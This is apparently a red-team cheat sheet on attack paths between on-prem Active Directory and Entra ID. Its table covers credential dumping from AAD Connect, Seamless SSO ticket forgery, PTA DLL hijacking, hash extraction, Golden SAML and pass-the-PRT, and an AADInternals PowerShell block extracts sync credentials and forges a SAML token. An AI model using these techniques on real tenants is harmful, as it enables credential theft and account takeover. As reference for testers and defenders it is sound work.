# Hybrid AD / Entra ID (Azure AD) Pivots

| Pivot | Path |
|-------|------|
| AAD Connect server compromise | Dump MSOL_ account → DCSync on-prem |
| Seamless SSO | Forge Kerberos ticket for `AZUREADSSOACC$` → cloud SSO any user |
| PTA agent | DLL hijack `Microsoft.Azure.SecurityTokenService` → harvest cleartext |
| PHS hash sync | Read on-prem hashes from AAD Connect SQL (ADSync DB) |
| Federated trust | Forge SAML token via stolen ADFS token-signing cert (Golden SAML) |
| Pass-the-PRT | Steal PRT cookie from device → cloud session as user |

```powershell
# AADInternals — Hybrid identity attack toolkit
Get-AADIntADSyncCredentials  # Extract MSOL_ creds from AAD Connect
Open-AADIntOffice365Portal -AccessToken $token
New-AADIntSAMLToken -ImmutableID 'a==' -Issuer 'http://sts/adfs/services/trust' \
  -PfxFileName 'token-signing.pfx'
```

---
